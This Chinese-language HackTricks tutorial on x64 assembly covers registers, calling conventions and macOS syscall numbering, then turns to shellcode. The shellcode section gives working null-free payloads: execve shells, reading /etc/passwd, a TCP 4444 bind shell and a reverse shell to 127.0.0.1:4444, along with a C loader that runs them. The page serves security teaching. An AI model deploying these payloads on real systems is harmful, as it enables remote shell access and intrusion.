# <span class="translation-source-anchor" id="introduction-to-x64"></span>x64 简介

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**x64 简介**

x64 也称为 x86-64 或 AMD64，是 x86 指令集架构的 64 位扩展。它至今仍广泛用于桌面和服务器计算，也是基于 Intel 处理器的 Mac 所采用的架构；Apple 芯片 Mac 则使用 arm64。Intel 的架构手册定义了下文概述的寄存器、指令集和运行模式。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="registers"></span>**寄存器**

x64 扩展了 x86 架构，包含**16 个通用寄存器**，分别为 `rax`、`rbx`、`rcx`、`rdx`、`rbp`、`rsp`、`rsi`、`rdi`，以及从 `r8` 到 `r15`。每个寄存器都可以存储一个**64 位**（8 字节）的值。这些寄存器还具有 32 位、16 位和 8 位子寄存器，用于兼容性和特定任务。

1. **`rax`** - 传统上用于存放函数的**返回值**。
2. **`rbx`** - 常用作内存操作的**基址寄存器**。
3. **`rcx`** - 常用于**循环计数器**。
4. **`rdx`** - 用途多样，包括扩展算术运算。
5. **`rbp`** - 栈帧的**基址指针**。
6. **`rsp`** - **栈指针**，用于跟踪栈顶位置。
7. **`rsi`** 和 **`rdi`** - 用作字符串/内存操作中的**源**索引和**目标**索引。
8. **`r8`** 至 **`r15`** - x64 引入的其他通用寄存器。

### <span class="translation-source-anchor" id="calling-convention"></span>**调用约定**

x64 调用约定因操作系统而异。例如：

- **Windows**：前**四个参数**通过寄存器 **`rcx`**、**`rdx`**、**`r8`** 和 **`r9`** 传递。其余参数压入栈中。返回值存放在 **`rax`** 中。
- **System V（常用于类 UNIX 系统）**：前**六个整数或指针参数**通过寄存器 **`rdi`**、**`rsi`**、**`rdx`**、**`rcx`**、**`r8`**、以及 **`r9`** 传递。返回值也存放在 **`rax`** 中。

如果函数的输入参数超过六个，**其余参数将通过栈传递**。栈指针 **RSP** 必须**按 16 字节对齐**，也就是说，在执行任何调用之前，它指向的地址必须能被 16 整除。这意味着通常我们需要在调用函数之前，确保 RSP 在 shellcode 中正确对齐。不过在实践中，即使不满足这一要求，系统调用很多时候仍然可以正常工作。

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Swift 中的调用约定

Swift 有自己的**调用约定**，可在[**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64)中找到。

### <span class="translation-source-anchor" id="common-instructions"></span>**常见指令**

x64 指令集十分丰富，既兼容早期的 x86 指令，也引入了新的指令。

- **`mov`**：**将**一个值从一个**寄存器**或**内存位置**移动到另一个位置。
  - 示例：`mov rax, rbx` — 将`rbx`中的值移动到`rax`。
- **`push`** 和 **`pop`**：将值压入**栈**中或从栈中弹出。
  - 示例：`push rax` — 将`rax`中的值压入栈中。
  - 示例：`pop rax` — 将栈顶的值弹出到`rax`中。
- **`add`** 和 **`sub`**：**加法**和**减法**运算。
  - 示例：`add rax, rcx` — 将`rax`和`rcx`中的值相加，并将结果存入`rax`。
- **`mul`** 和 **`div`**：**乘法**和**除法**运算。注意：这些指令在操作数的使用方面有特定行为。
- **`call`** 和 **`ret`**：用于**调用函数**和**从函数返回**。
- **`int`**：用于触发软件**中断**。例如，`int 0x80` 曾用于 32 位 x86 Linux 的系统调用。
- **`cmp`**：**比较**两个值，并根据结果设置 CPU 标志位。
  - 示例：`cmp rax, rdx` — 比较`rax`和`rdx`。
- **`je`、`jne`、`jl`、`jge`……**：**条件跳转**指令，根据先前`cmp`或测试指令的结果改变控制流。
  - 示例：执行`cmp rax, rdx`指令后，`je label` — 如果`rax`等于`rdx`，则跳转到`label`。
- **`syscall`**：用于某些 x64 系统（如现代 Unix）中的**系统调用**。
- **`sysenter`**：某些平台上的优化型**系统调用**指令。

### <span class="translation-source-anchor" id="function-prologue"></span>**函数序言**

1. **将旧的基址指针压入栈**：`push rbp`（保存调用者的基址指针）
2. **将当前栈指针移至基址指针**：`mov rbp, rsp`（为当前函数设置新的基址指针）
3. **在栈上为局部变量分配空间**：`sub rsp, <size>`（其中 `<size>` 是所需的字节数）

### <span class="translation-source-anchor" id="function-epilogue"></span>**函数尾声**

1. **将当前基址指针移至栈指针**：`mov rsp, rbp`（释放局部变量占用的空间）
2. **将旧的基址指针从栈中弹出**：`pop rbp`（恢复调用者的基址指针）
3. **返回**：`ret`（将控制权返回给调用者）

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>系统调用

系统调用有不同的类别，[**可在此处查看**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h)**：**

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

接下来，可以[**在此网址**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master)查找每个系统调用的编号 **：**

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

因此，要从 **Unix/BSD 类别**调用 `open` 系统调用（**5**），需要加上：`0x2000000`

所以，调用 open 的系统调用编号应为 `0x2000005`

### <span class="translation-source-anchor" id="shellcodes"></span>Shellcode

编译方法：

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

提取字节的方法：

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>用于测试 shellcode 的 C 代码</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### Shell

以下最简示例使用 macOS x86-64 系统调用约定调用 `execve`：

有关对应的 ARM64 实现及其原始 shellcode 源码，请参阅[ARM64 基础汇编页面](arm64-basic-assembly.md#shell)。

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>使用 cat 读取

目标是执行 `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`，因此第二个参数（x1）是一个参数数组（在内存中，这意味着它是一个地址栈）。

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>使用 sh 调用命令

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### <span class="translation-source-anchor" id="bind-shell"></span>绑定 Shell

来自 [https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html) 的绑定 Shell，使用 **端口 4444**<sup>[[2]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>反向 Shell

来自 [https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html) 的反向 Shell。反向 Shell 连接到 **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Intel - Intel 64 和 IA-32 架构软件开发人员手册](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm - macOS TCP 4444 绑定 Shell（无空字符）Shellcode](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm - macOS 127.0.0.1:4444 反向 Shell Shellcode](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
